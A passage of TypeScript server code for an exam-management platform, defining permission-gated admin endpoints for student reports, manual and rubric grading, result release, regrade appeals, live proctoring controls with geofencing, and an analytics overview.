    summary = parts.join(" ");
  }

  return { points, overall, subjects, summary };
}

// Per-student progress report (aggregated; rendered as a printable PDF on the
// client, and as the richer AdminStudentReport bento view on screen).
app.get("/api/admin/students/:id/report", requirePermission("students.report_view"), async (req, res) => {
  const student = db.data!.users.find((u) => u.id === req.params.id && u.tenantId === currentTenantId(req) && u.role === "candidate");
  if (!student) return res.status(404).json({ error: "Student not found." });
  const examOf = (id: string) => db.data!.exams.find((e) => e.id === id);
  const attempts = db.data!.attempts
    .filter((a) => a.candidateId === student.id && a.status === "submitted" && !examOf(a.examId)?.practice)
    .sort((a, b) => (b.submittedAt ?? "").localeCompare(a.submittedAt ?? ""));

  // Per-attempt integrity: same convention as the institution-wide health
  // score (Analytics Overview) — 100 unless a non-"info" proctor event was
  // logged against the attempt, in which case a fixed deduction per flagged
  // event applies (floor 0). Real, derived from real proctor events.
  const evMap = await proctorStore.forAttempts(attempts.map((a) => a.id));
  const integrityFor = (attemptId: string): number => {
    const flagged = (evMap.get(attemptId) ?? []).filter((e) => e.severity !== "info");
    return flagged.length ? Math.max(0, 100 - flagged.length * 15) : 100;
  };

  const exams = attempts.map((a) => {
    const exam = examOf(a.examId);
    return {
      examTitle: exam?.title ?? "Examination", examCode: exam?.code ?? "", subject: exam?.subject ?? null,
      score: a.score ?? 0, rawScore: a.rawScore ?? a.score ?? 0, letter: letterFor(a.score ?? 0, exam?.gradeBands),
      passed: a.passed ?? false, submittedAt: a.submittedAt, gradingStatus: a.gradingStatus ?? "auto_graded",
      integrity: integrityFor(a.id),
    };
  });
  const scores = exams.map((e) => e.score);
  const certificates = db.data!.certificates
    .filter((c) => c.candidateId === student.id)
    .map((c) => ({ certNumber: c.certNumber, examTitle: examOf(c.examId)?.title ?? "Examination", score: c.score, issuedAt: c.issuedAt }));
  // Attendance roll-up + raw registration list (includes not-yet-attempted registrations).
  const regs = db.data!.registrations.filter((r) => r.candidateId === student.id && !examOf(r.examId)?.practice);
  const attendance = {
    registered: regs.length,
    sat: regs.filter((r) => r.status === "submitted").length,
    checkedIn: regs.filter((r) => r.checkedInAt).length,
    late: regs.filter((r) => r.flaggedLate).length,
  };
  const registrations = [...regs]
    .sort((a, b) => (b.createdAt ?? "").localeCompare(a.createdAt ?? ""))
    .map((r) => {
      const exam = examOf(r.examId);
      return {
        examTitle: exam?.title ?? "Examination", examCode: exam?.code ?? "",
        scheduledStart: r.scheduledStart, status: r.status, confirmed: r.approval === "confirmed",
      };
    });

  // Overall per-student integrity score: same "1 - flagged/total" shape as the
  // institution-wide health score, scoped to just this student's attempts.
  const flaggedAttempts = attempts.filter((a) => (evMap.get(a.id) ?? []).some((e) => e.severity !== "info")).length;
  const integrityScore = attempts.length ? Math.max(0, Math.round((1 - flaggedAttempts / attempts.length) * 100)) : 100;

  // Subject-vs-class-average trend for the student's most-attempted subject
  // (matches the single-line-vs-class-avg shape used on the candidate's own
  // dashboard, /api/my/score-trend) — real monthly averages, 6-month window.
  const subjectCounts = new Map<string, number>();
  for (const e of exams) if (e.subject) subjectCounts.set(e.subject, (subjectCounts.get(e.subject) ?? 0) + 1);
  const topSubject = [...subjectCounts.entries()].sort((a, b) => b[1] - a[1])[0]?.[0] ?? null;
  let subjectTrend: { subject: string; points: { month: string; myScore: number | null; classAvg: number | null }[] } | null = null;
  if (topSubject) {
    const monthKey = (iso: string) => iso.slice(0, 7);
    const inSubject = db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === student.tenantId && a.submittedAt && typeof a.score === "number" && examOf(a.examId)?.subject === topSubject);
    const months: string[] = [];
    const cursor = new Date(); cursor.setDate(1);
    for (let i = 5; i >= 0; i--) { const d = new Date(cursor.getFullYear(), cursor.getMonth() - i, 1); months.push(`${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}`); }
    const points = months.map((key) => {
      const inMonth = inSubject.filter((a) => monthKey(a.submittedAt!) === key);
      const mine = inMonth.filter((a) => a.candidateId === student.id);
      const avg = (rows: typeof inMonth) => rows.length ? Math.round(rows.reduce((s, a) => s + (a.score ?? 0), 0) / rows.length) : null;
      return { month: new Date(`${key}-01`).toLocaleDateString(undefined, { month: "short" }), myScore: avg(mine), classAvg: avg(inMonth) };
    });
    subjectTrend = { subject: topSubject, points };
  }

  res.json({
    student: { name: student.name, email: student.email, studentClass: student.studentClass ?? null, gender: student.gender ?? null, phone: student.phone ? (decryptString(student.phone) ?? null) : null, accommodationsExtraMinutes: student.accommodationsExtraMinutes ?? 0 },
    summary: {
      attempts: exams.length,
      avgScore: scores.length ? Math.round(scores.reduce((s, x) => s + x, 0) / scores.length) : null,
      best: scores.length ? Math.max(...scores) : null,
      passed: exams.filter((e) => e.passed).length,
      failed: exams.filter((e) => !e.passed).length,
      passRate: exams.length ? Math.round((exams.filter((e) => e.passed).length / exams.length) * 100) : 0,
      certificates: certificates.length,
      gpa: cumulativeGpa(scores),
      enrolled: regs.length,
      integrityScore,
    },
    exams, certificates, attendance, registrations, subjectTrend,
    trend: buildStudentTrend(student.id),
    generatedAt: now(),
    org: (student.tenantId ? getOrgSettings(student.tenantId).name : null) || "Oriole",
  });
});

// Set a student's accommodation (extra minutes added to every exam deadline).
app.patch("/api/admin/candidates/:id/accommodations", requirePermission("students.manage"), async (req, res) => {
  const u = db.data!.users.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req) && x.role === "candidate");
  if (!u) return res.status(404).json({ error: "Student not found." });
  const m = Number(req.body?.extraMinutes);
  u.accommodationsExtraMinutes = Number.isFinite(m) && m > 0 ? Math.min(600, Math.floor(m)) : 0;
  await db.upsert("users", u);
  await recordAudit(req, "accommodation.updated", `${u.name}: +${u.accommodationsExtraMinutes} min`);
  res.json({ accommodationsExtraMinutes: u.accommodationsExtraMinutes });
});

// AI natural-language narrative of a student's cross-subject trend.
app.post("/api/admin/students/:id/trend-narrative", requirePermission("students.manage"), async (req, res) => {
  if (!aiEnabled()) return res.status(503).json({ error: "AI is not configured. Set ANTHROPIC_API_KEY or AI_BASE_URL+AI_API_KEY on the server." });
  const student = db.data!.users.find((u) => u.id === req.params.id && u.tenantId === currentTenantId(req) && u.role === "candidate");
  if (!student) return res.status(404).json({ error: "Student not found." });
  const trend = buildStudentTrend(student.id);
  if (!trend.subjects.length) return res.status(400).json({ error: "No completed exams to summarise yet." });
  const summary = [
    `Student: ${student.name}`,
    `Overall direction: ${trend.overall.trend} (${trend.overall.delta >= 0 ? "+" : ""}${trend.overall.delta}% second half vs first half)`,
    "Subjects (highest average first):",
    ...trend.subjects.map((s) => `- ${s.subject}: average ${s.avg}%, best ${s.best}%, ${s.attempts} exam(s), trend ${s.trend}`),
  ].join("\n");
  try {
    const r = await narrateTrend(summary);
    res.json(r);
  } catch (e) {
    logger.error({ err: String(e) }, "trend narrative failed");
    res.status(502).json({ error: "Couldn't reach the AI service right now — please try again." });
  }
});

app.get("/api/admin/attempts/:id", requirePermission("monitor.view"), async (req, res) => {
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.tenantId === currentTenantId(req));
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  const exam = db.data!.exams.find((e) => e.id === attempt.examId)!;
  const candidate = db.data!.users.find((u) => u.id === attempt.candidateId);
  const questions = servedQuestions(attempt);
  const answers = await answerStore.forAttempt(attempt.id);
  const review = questions.map((rawQ) => {
    const q = attemptQuestion(rawQ, attempt);
    const ans = answers.find((a) => a.questionId === q.id);
    return {
      answerId: ans?.id ?? null,
      questionId: q.id,
      prompt: q.prompt, type: q.type, points: q.points,
      yourAnswer: displayAnswer(q, ans?.value), correctAnswer: displayCorrect(q), correct: ans?.correct ?? false,
      awardedPoints: ans?.awardedPoints ?? 0,
      needsReview: ans?.needsReview ?? false,
      recoveredLate: ans?.recoveredLate ?? false,
      gradedBy: ans?.gradedBy ?? "auto",
      feedback: ans?.feedback ?? null,
      rubric: q.rubric ?? null,
      rubricScores: ans?.rubricScores ?? null,
      explanation: q.explanation ?? null,
      answerFormat: q.answerFormat ?? null,
      // For file-upload answers, pass the raw payload so a grader can open/download it.
      fileUpload: q.type === "file_upload" ? parseFileUpload(ans?.value) : null,
      // For media_comprehension, the stimulus the grader needs to see alongside the
      // answer — media through the authenticated admin endpoint, never raw data.
      // A follow-up question in a passage group resolves the shared passage owner's
      // text (the field is only populated on the "owner" question itself).
      media: q.type === "media_comprehension" ? {
        kind: q.mediaKind ?? null,
        urls: (q.mediaAssetIds ?? []).map((id) => `/api/admin/media/${id}`),
        externalUrl: q.mediaExternalUrl ?? null,
        passageText: q.passageGroupId
          ? (questions.find((o) => o.passageGroupId === q.passageGroupId && o.passageText)?.passageText ?? null)
          : (q.passageText ?? null),
      } : null,
    };
  });
  const events = cleanEvents(await proctorStore.forAttempt(attempt.id), attempt.submittedAt);
  // Double-blind grading: hide identity (name, email, ref, webcam imagery) while marking.
  const anon = isAnonymized(attempt, exam);
  const reg = db.data!.registrations.find((r) => r.id === attempt.registrationId);
  res.json({
    attempt,
    exam,
    anonymous: anon,
    candidate: anon ? { name: anonLabel(attempt.id), email: "" } : { name: candidate?.name ?? "Candidate", email: candidate?.email ?? "" },
    review,
    gradingStatus: attempt.gradingStatus ?? "auto_graded",
    pendingCount: review.filter((r) => r.needsReview).length,
    proctorEvents: events,
    certificate: db.data!.certificates.find((c) => c.attemptId === attempt.id) ?? null,
    integrity: scoreOf(events),
    integrityBreakdown: breakdownOf(events),
    secondMark: attempt.secondMark ?? null,
    studentRef: anon ? null : (reg?.studentRef ?? null),
    verificationPhoto: anon ? null : (reg?.verificationPhoto ? (decryptString(reg.verificationPhoto) ?? null) : null),
    registrationId: attempt.registrationId,
    idDocumentPhoto: anon ? null : (reg?.idDocumentPhoto ? (decryptString(reg.idDocumentPhoto) ?? null) : null),
    idVerified: anon ? false : !!reg?.idVerified,
    idVerifiedBy: anon ? null : (reg?.idVerifiedBy ?? null),
    roomScanPhotos: anon ? [] : (reg?.roomScanPhotos ?? []).map((s) => decryptString(s) ?? s),
    snapshot: anon ? null : await latestSnapshot(attempt.id),
    snapshots: anon ? [] : (await snapshotStore.forAttempt(attempt.id)).map((s) => ({ id: s.id, dataUrl: decryptString(s.dataUrl), at: s.at })),
  });
});

// ---------------------------------------------------------------- MANUAL GRADING
// Review queue: submitted attempts that still have short answers awaiting a human grade.
// Batch 6 of the permission migration (see test/permissions.test.ts):
// grading.view/grading.grade already matched GRADERS exactly.
app.get("/api/admin/grading/queue", requirePermission("grading.view"), async (req, res) => {
  const pendingAttempts = db.data!.attempts.filter((a) => a.gradingStatus === "pending_review" && a.tenantId === currentTenantId(req));
  const ansMap = await answerStore.forAttempts(pendingAttempts.map((a) => a.id));
  const queue = pendingAttempts
    .map((a) => {
      const exam = db.data!.exams.find((e) => e.id === a.examId);
      const candidate = db.data!.users.find((u) => u.id === a.candidateId);
      const answers = ansMap.get(a.id) ?? [];
      const anon = isAnonymized(a, exam);
      return {
        attemptId: a.id,
        candidateName: anon ? anonLabel(a.id) : (candidate?.name ?? "Candidate"),
        candidateEmail: anon ? "" : (candidate?.email ?? ""),
        anonymous: anon,
        examTitle: exam?.title ?? "Examination",
        submittedAt: a.submittedAt,
        provisionalScore: a.score ?? 0,
        toGrade: answers.filter((an) => an.needsReview).length,
      };
    })
    .sort((x, y) => (x.submittedAt ?? "").localeCompare(y.submittedAt ?? ""));
  res.json({ queue, total: queue.length });
});

// Award points (and optional feedback) to a single answer, then recompute the attempt.
app.patch("/api/admin/answers/:id/grade", requirePermission("grading.grade"), async (req, res) => {
  const ans = await answerStore.byId(String(req.params.id));
  if (!ans) return res.status(404).json({ error: "Answer not found." });
  const ownerAttempt = db.data!.attempts.find((a) => a.id === ans.attemptId && a.tenantId === currentTenantId(req));
  if (!ownerAttempt) return res.status(404).json({ error: "Answer not found." });
  const question = db.data!.questions.find((q) => q.id === ans.questionId);
  if (!question) return res.status(400).json({ error: "Question not found." });

  let awarded: number;
  if (question.rubric?.length && req.body?.rubricScores && typeof req.body.rubricScores === "object") {
    // Rubric grading: total = sum of per-criterion scores (each clamped to its max).
    const scores: Record<string, number> = {};
    for (const c of question.rubric) scores[c.id] = Math.max(0, Math.min(c.maxPoints, Number(req.body.rubricScores[c.id]) || 0));
    ans.rubricScores = scores;
    awarded = rubricTotal(question.rubric, scores, question.points);
  } else {
    const raw = Number(req.body?.awardedPoints);
    if (!Number.isFinite(raw)) return res.status(400).json({ error: "awardedPoints must be a number." });
    awarded = Math.max(0, Math.min(question.points, Math.round(raw)));
  }

  ans.awardedPoints = awarded;
  ans.correct = awarded >= question.points;
  ans.needsReview = false;
  ans.gradedBy = "manual";
  if (typeof req.body?.feedback === "string") ans.feedback = req.body.feedback.slice(0, 1000) || null;

  const attempt = ownerAttempt;
  // Recompute from the attempt's full answer set, with the just-graded answer applied.
  const answers = await answerStore.forAttempt(attempt.id);
  const idx = answers.findIndex((a) => a.id === ans.id);
  if (idx >= 0) answers[idx] = ans; else answers.push(ans);
  recomputeAttempt(attempt, answers);
  const remaining = answers.filter((a) => a.needsReview).length;
  await answerStore.upsert(ans);
  await db.upsert("attempts", attempt);
  res.json({ answer: ans, attempt, remaining });
});

// Publish a graded result: finalize score, issue certificate on pass, mark released.
app.post("/api/admin/attempts/:id/release", requirePermission("results.release"), async (req, res) => {
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.tenantId === currentTenantId(req));
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  const answers = await answerStore.forAttempt(attempt.id);
  const remaining = answers.filter((a) => a.needsReview).length;
  if (remaining > 0) {
    return res.status(409).json({ error: `${remaining} answer(s) still need grading before release.` });
  }
  recomputeAttempt(attempt, answers);
  attempt.gradingStatus = "released";
  attempt.releasedAt = now();
  const certificate = attempt.passed ? issueCertificate(attempt) : null;
  await db.upsert("attempts", attempt);
  if (certificate) await db.upsert("certificates", certificate);
  await recordAudit(req, "result.released", `${db.data!.users.find((u) => u.id === attempt.candidateId)?.name ?? "Candidate"} · ${attempt.score}%`);
  void notifyResultReleased(attempt);
  dispatchWebhook(attempt.tenantId ?? null, "result.released", { attemptId: attempt.id, examId: attempt.examId, candidateId: attempt.candidateId, score: attempt.score, passed: attempt.passed });
  res.json({ attempt, certificate });
});

// Bulk release: publish every fully-graded pending-review attempt for an exam at once.
app.post("/api/admin/exams/:id/release-all", requirePermission("results.release"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const pending = db.data!.attempts.filter((a) => a.examId === exam.id && a.gradingStatus === "pending_review");
  let released = 0, skipped = 0;
  for (const attempt of pending) {
    const answers = await answerStore.forAttempt(attempt.id);
    if (answers.some((a) => a.needsReview)) { skipped++; continue; } // still has ungraded answers
    recomputeAttempt(attempt, answers);
    attempt.gradingStatus = "released";
    attempt.releasedAt = now();
    const cert = attempt.passed ? issueCertificate(attempt) : null;
    await db.upsert("attempts", attempt);
    if (cert) await db.upsert("certificates", cert);
    void notifyResultReleased(attempt);
    released++;
  }
  await recordAudit(req, "results.released_bulk", `${released} for ${exam.title}`);
  res.json({ released, skipped });
});

// Re-apply the current grade scale to every submitted attempt for an exam.
app.post("/api/admin/exams/:id/recompute-results", requirePermission("results.manage"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const submitted = db.data!.attempts.filter((a) => a.examId === exam.id && a.status === "submitted");
  for (const attempt of submitted) {
    const answers = await answerStore.forAttempt(attempt.id);
    recomputeAttempt(attempt, answers);
    await db.upsert("attempts", attempt);
  }
  await recordAudit(req, "results.recomputed", `${submitted.length} for ${exam.title}`);
  res.json({ updated: submitted.length });
});

// Record an independent second-marker score for reconciliation (double-blind grading).
app.post("/api/admin/attempts/:id/second-mark", requirePermission("grading.grade"), async (req, res) => {
  const attempt = db.data!.attempts.find((a) => a.id === req.params.id && a.tenantId === currentTenantId(req));
  if (!attempt) return res.status(404).json({ error: "Attempt not found." });
  const user = currentUser(req)!;
  const raw = Number(req.body?.score);
  if (!Number.isFinite(raw)) return res.status(400).json({ error: "A score (0–100) is required." });
  const score = Math.max(0, Math.min(100, Math.round(raw)));
  attempt.secondMark = { graderId: user.id, graderName: user.name, score, at: now() };
  await db.upsert("attempts", attempt);
  await recordAudit(req, "result.second_marked", `${attempt.score}% vs ${score}%`);
  res.json({ secondMark: attempt.secondMark, firstScore: attempt.score, discrepancy: Math.abs((attempt.score ?? 0) - score) });
});

// ---- admin: regrade / appeals queue ----
app.get("/api/admin/regrades", requirePermission("grading.regrade"), (req, res) => {
  const tenantId = currentTenantId(req);
  const rows = db.data!.regradeRequests
    .filter((r) => r.tenantId === tenantId)
    .map((r) => {
      const exam = db.data!.exams.find((e) => e.id === r.examId);
      const cand = db.data!.users.find((u) => u.id === r.candidateId);
      const attempt = db.data!.attempts.find((a) => a.id === r.attemptId);
      return { ...r, examTitle: exam?.title ?? "Examination", candidateName: cand?.name ?? "Candidate", currentScore: attempt?.score ?? null };
    })
    .sort((a, b) => (a.status === "open" ? 0 : 1) - (b.status === "open" ? 0 : 1) || (b.createdAt).localeCompare(a.createdAt));
  res.json({ requests: rows, open: rows.filter((r) => r.status === "open").length });
});

app.post("/api/admin/regrades/:id/resolve", requirePermission("grading.regrade"), async (req, res) => {
  const r = db.data!.regradeRequests.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!r) return res.status(404).json({ error: "Request not found." });
  const user = currentUser(req)!;
  r.status = req.body?.status === "rejected" ? "rejected" : "resolved";
  r.response = String(req.body?.response ?? "").slice(0, 2000) || null;
  r.resolvedAt = now();
  r.resolvedBy = user.name;
  // Optional score adjustment when resolving in the candidate's favour.
  const newScore = Number(req.body?.newScore);
  if (r.status === "resolved" && Number.isFinite(newScore)) {
    const attempt = db.data!.attempts.find((a) => a.id === r.attemptId);
    if (attempt) {
      const exam = db.data!.exams.find((e) => e.id === attempt.examId);
      const sc = Math.max(0, Math.min(100, Math.round(newScore)));
      r.scoreAfter = sc;
      attempt.score = sc;
      attempt.passed = sc >= (exam?.passingScore ?? 0);
      const cert = attempt.passed ? issueCertificate(attempt) : null;
      await db.upsert("attempts", attempt);
      if (cert) await db.upsert("certificates", cert);
      void notifyResultReleased(attempt);
    }
  }
  await db.upsert("regradeRequests", r);
  await recordAudit(req, "regrade.resolved", `${r.status}${r.scoreAfter != null ? ` → ${r.scoreAfter}%` : ""}`);
  res.json({ request: r });
});

// ---- admin: live monitor ----
app.get("/api/admin/live", requirePermission("monitor.view"), async (req, res) => {
  const inProgress = db.data!.attempts.filter((a) => a.status === "in_progress" && a.tenantId === currentTenantId(req));
  const evMap = await proctorStore.forAttempts(inProgress.map((a) => a.id));
  const answeredCounts = await answerStore.answeredCounts(inProgress.map((a) => a.id));
  const geoMap = await geofenceStore.forAttempts(inProgress.map((a) => a.id));
  const snapMap = req.query.snapshots === "0" ? null : await snapshotStore.latestForAttempts(inProgress.map((a) => a.id));
  // Look names and question counts up once instead of scanning whole tables per session.
  const candidateIds = new Set(inProgress.map((a) => a.candidateId));
  const names = new Map<string, string>();
  for (const u of db.data!.users) if (candidateIds.has(u.id)) names.set(u.id, u.name);
  const examIds = new Set(inProgress.map((a) => a.examId));
  const qCounts = new Map<string, number>();
  for (const q of db.data!.questions) if (examIds.has(q.examId)) qCounts.set(q.examId, (qCounts.get(q.examId) ?? 0) + 1);
  const userName = (id: string) => names.get(id) ?? "Candidate";
  const sessions = inProgress.map((a) => {
    const exam = db.data!.exams.find((e) => e.id === a.examId);
    const events = evMap.get(a.id) ?? [];
    const questionCount = qCounts.get(a.examId) ?? 0;
    const answeredCount = answeredCounts.get(a.id) ?? 0;
    const geoLogs = geoMap.get(a.id) ?? [];
    const lastGeo = geoLogs[geoLogs.length - 1] ?? null;
    return {
      attemptId: a.id,
      examId: a.examId,
      candidateName: userName(a.candidateId),
      examTitle: exam?.title ?? "Examination",
      startedAt: a.startedAt,
      durationMinutes: a.durationMinutes,
      flagCount: flaggedCount(events),
      integrity: scoreOf(events),
      answeredCount,
      questionCount,
      recentEvents: events.slice(-4).reverse(),
      snapshot: snapMap?.has(a.id) ? (decryptString(snapMap.get(a.id)!.dataUrl) ?? null) : null,
      paused: !!a.paused,
      pauseReason: a.pauseReason ?? null,
      geofence: exam?.lockdown?.requireGeofence ? {
        continuousMonitoring: !!exam.lockdown.geofenceContinuousMonitoring,
        centers: exam.lockdown.geofenceCenters ?? [],
        graceSeconds: exam.lockdown.geofenceGraceSeconds ?? 120,
        policy: exam.lockdown.geofenceExitPolicy ?? "warn",
        lat: lastGeo?.lat ?? null,
        lng: lastGeo?.lng ?? null,
        distanceMeters: lastGeo?.distanceMeters ?? null,
        inside: lastGeo?.insideGeofence ?? null,
        lastCheckAt: lastGeo?.at ?? null,
        outsideSince: a.geofenceOutsideSince ?? null,
        locked: !!a.geofenceLocked,
      } : null,
    };
  });
  res.json({ sessions });
});

// Live detail for the intervene drawer: full event timeline + snapshot strip + state.
app.get("/api/admin/attempts/:id/live", requirePermission("monitor.view"), async (req, res) => {
  const a = db.data!.attempts.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!a) return res.status(404).json({ error: "Attempt not found." });
  const exam = db.data!.exams.find((e) => e.id === a.examId);
  const candidate = db.data!.users.find((u) => u.id === a.candidateId);
  const events = cleanEvents(await proctorStore.forAttempt(a.id), a.submittedAt);
  const snaps = (await snapshotStore.forAttempt(a.id)).map((s) => ({ id: s.id, dataUrl: decryptString(s.dataUrl), at: s.at }));
  const questionCount = db.data!.questions.filter((q) => q.examId === a.examId).length;
  const answeredCount = (await answerStore.forAttempt(a.id)).filter((an) => an.value).length;
  const geoLogs = await geofenceStore.forAttempt(a.id);
  const lastGeo = geoLogs[geoLogs.length - 1] ?? null;
  res.json({
    attemptId: a.id,
    candidateName: candidate?.name ?? "Candidate",
    examTitle: exam?.title ?? "Examination",
    status: a.status,
    paused: !!a.paused,
    pauseReason: a.pauseReason ?? null,
    terminated: !!a.terminated,
    messages: a.proctorMessages ?? [],
    events: events.slice().reverse(),
    snapshots: snaps,
    integrity: scoreOf(events),
    flagCount: flaggedCount(events),
    answeredCount, questionCount,
    deadlineAt: new Date(attemptDeadlineMs(a)).toISOString(),
    serverNow: now(),
    geofence: exam?.lockdown?.requireGeofence ? {
      continuousMonitoring: !!exam.lockdown.geofenceContinuousMonitoring,
      centers: exam.lockdown.geofenceCenters ?? [],
      graceSeconds: exam.lockdown.geofenceGraceSeconds ?? 120,
      policy: exam.lockdown.geofenceExitPolicy ?? "warn",
      lat: lastGeo?.lat ?? null,
      lng: lastGeo?.lng ?? null,
      distanceMeters: lastGeo?.distanceMeters ?? null,
      inside: lastGeo?.insideGeofence ?? null,
      lastCheckAt: lastGeo?.at ?? null,
      outsideSince: a.geofenceOutsideSince ?? null,
      locked: !!a.geofenceLocked,
      history: geoLogs.slice(-20).reverse(),
    } : null,
  });
});

// Proctor override: clear an auto-applied geofence pause/lock (e.g. a GPS glitch), letting
// the candidate continue without needing to physically return first. Does not touch a
// manual proctor pause, and cannot undo an auto-submit/terminate (the exam has already ended).
app.post("/api/admin/attempts/:id/geofence-override", requirePermission("monitor.control"), async (req, res) => {
  const a = db.data!.attempts.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!a) return res.status(404).json({ error: "Attempt not found." });
  if (a.status !== "in_progress") return res.status(409).json({ error: "Attempt is not in progress." });
  a.geofenceOutsideSince = null;
  a.geofenceLocked = false;
  if (a.geofencePauseAuto && a.paused) {
    a.pausedMs = (a.pausedMs ?? 0) + Math.max(0, Date.now() - new Date(a.pausedAt ?? now()).getTime());
    a.paused = false; a.pausedAt = null; a.geofencePauseAuto = false;
  }
  await db.upsert("attempts", a);
  await recordAudit(req, "proctor.geofence_override", `${db.data!.users.find((u) => u.id === a.candidateId)?.name ?? "candidate"}`);
  res.json({ ok: true, deadlineAt: new Date(attemptDeadlineMs(a)).toISOString() });
});

// Proctor → candidate message.
app.post("/api/admin/attempts/:id/message", requirePermission("monitor.control"), async (req, res) => {
  const a = db.data!.attempts.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!a) return res.status(404).json({ error: "Attempt not found." });
  const text = String(req.body?.text ?? "").trim().slice(0, 500);
  if (!text) return res.status(400).json({ error: "Message text is required." });
  a.proctorMessages = [...(a.proctorMessages ?? []), { id: nanoid(8), text, at: now() }];
  await db.upsert("attempts", a);
  await recordAudit(req, "proctor.message", `to ${db.data!.users.find((u) => u.id === a.candidateId)?.name ?? "candidate"}`);
  res.json({ messages: a.proctorMessages });
});

// Pause / resume an attempt (freezes the candidate's timer).
app.post("/api/admin/attempts/:id/pause", requirePermission("monitor.control"), async (req, res) => {
  const a = db.data!.attempts.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!a) return res.status(404).json({ error: "Attempt not found." });
  if (a.status !== "in_progress") return res.status(409).json({ error: "Attempt is not in progress." });
  const pause = req.body?.paused !== false;
  const isBreak = req.body?.reason === "break";
  if (pause && !a.paused) { a.paused = true; a.pausedAt = now(); a.pauseReason = isBreak ? "break" : "proctor"; }
  else if (!pause && a.paused) {
    a.pausedMs = (a.pausedMs ?? 0) + Math.max(0, Date.now() - new Date(a.pausedAt ?? now()).getTime());
    a.paused = false; a.pausedAt = null; a.pauseReason = null;
    // A minute to settle back in (return to full screen, face the camera) without it counting against them.
    a.eventGraceUntil = new Date(Date.now() + 60_000).toISOString();
  }
  await db.upsert("attempts", a);
  await recordAudit(req, pause ? (isBreak ? "proctor.rest_break" : "proctor.pause") : "proctor.resume", a.id);
  res.json({ paused: !!a.paused, pauseReason: a.pauseReason ?? null, deadlineAt: new Date(attemptDeadlineMs(a)).toISOString() });
});

// Terminate (force-submit) an attempt.
app.post("/api/admin/attempts/:id/terminate", requirePermission("monitor.control"), async (req, res) => {
  const a = db.data!.attempts.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!a) return res.status(404).json({ error: "Attempt not found." });
  if (a.status === "submitted") return res.json({ ok: true, alreadySubmitted: true });
  const reason = String(req.body?.reason ?? "").trim().slice(0, 300) || "Terminated by proctor";
  await forceSubmitAttempt(a, reason);
  await recordAudit(req, "proctor.terminate", `${db.data!.users.find((u) => u.id === a.candidateId)?.name ?? "candidate"} · ${reason}`);
  res.json({ ok: true });
});

// Rich aggregation for the Results & Analytics dashboard — every field here is
// a real institution-wide figure derived from submitted attempts/registrations/
// questions; nothing is fabricated (no "loyalty score", "study hours", or
// "Bloom taxonomy" concept exists in this app's data model, so those mockup
// sections were mapped onto the closest real equivalents instead — see
// CHANGELOG.md for the mapping notes).
// A school's analytics summary is history (totals over months of results) and takes a noticeable share of a second to work out on a
// big school, so it is reused for 45 seconds — opening the page again, or several staff opening it, costs nothing.
const analyticsCache = createTtlCache<unknown>(45_000);
app.get("/api/admin/analytics-overview", requirePermission("results.view"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const cachedAnalytics = analyticsCache.get(tenantId ?? "");
  if (cachedAnalytics) return res.json(cachedAnalytics);
  const d = db.data!;
  // Looked up by id from these tables, not searched for one row at a time: with thousands of attempts the searching alone kept the
  // server busy for over a tenth of a second.
  const examsById = new Map(d.exams.map((e) => [e.id, e]));
  const usersById = new Map(d.users.map((u) => [u.id, u]));
  const questionsById = new Map(d.questions.map((q) => [q.id, q]));
  const departmentsById = new Map(d.departments.map((x) => [x.id, x]));
  const examById = (id: string) => examsById.get(id);
  const submitted = d.attempts.filter((a) => a.status === "submitted" && a.tenantId === tenantId && !examById(a.examId)?.practice);
  const avg = (xs: number[]) => (xs.length ? Math.round(xs.reduce((p, c) => p + c, 0) / xs.length) : 0);
  const nameOf = (id: string) => usersById.get(id)?.name ?? "Candidate";
  const scores = submitted.map((a) => a.score ?? 0);
  const subjectOf = (examId: string) => examById(examId)?.subject?.trim() || "General";

  // ---- Row 1: five stat cards, each with a real this-month-vs-last-month delta ----
  const nowD = new Date();
  const monthKey = (iso: string) => { const x = new Date(iso); return `${x.getFullYear()}-${x.getMonth()}`; };
  const thisMonthKey = `${nowD.getFullYear()}-${nowD.getMonth()}`;
  const lastMonthD = new Date(nowD.getFullYear(), nowD.getMonth() - 1, 1);
  const lastMonthKey = `${lastMonthD.getFullYear()}-${lastMonthD.getMonth()}`;
  const thisMonth = submitted.filter((a) => a.submittedAt && monthKey(a.submittedAt) === thisMonthKey);
  const lastMonth = submitted.filter((a) => a.submittedAt && monthKey(a.submittedAt) === lastMonthKey);
  // Real delta, or null when there's no prior-period baseline to compare against (never fabricated).
  const delta = (thisVal: number, lastVal: number | null): number | null => (lastVal === null ? null : Math.round(thisVal - lastVal));
  const passRateOf = (ax: Attempt[]) => (ax.length ? Math.round((ax.filter((a) => a.passed).length / ax.length) * 100) : null);

  const avgScore = scores.length ? Math.round(avg(scores)) : 0;
  const avgScoreLast = lastMonth.length ? avg(lastMonth.map((a) => a.score ?? 0)) : null;
  const highest = scores.length ? Math.max(...scores) : 0;
  const lowest = scores.length ? Math.min(...scores) : 0;
  const durations = submitted.filter((a) => a.submittedAt).map((a) => (new Date(a.submittedAt!).getTime() - new Date(a.startedAt).getTime()) / 60000).filter((m) => m > 0 && m < 24 * 60);
  const avgMin = durations.length ? Math.round(avg(durations)) : 0;
  let top = { name: "—", score: 0 };
  for (const a of submitted) { const s = a.score ?? 0; if (s > top.score) top = { name: nameOf(a.candidateId), score: s }; }

  const passRate = passRateOf(submitted);
  const passRateLast = lastMonth.length ? passRateOf(lastMonth) : null;

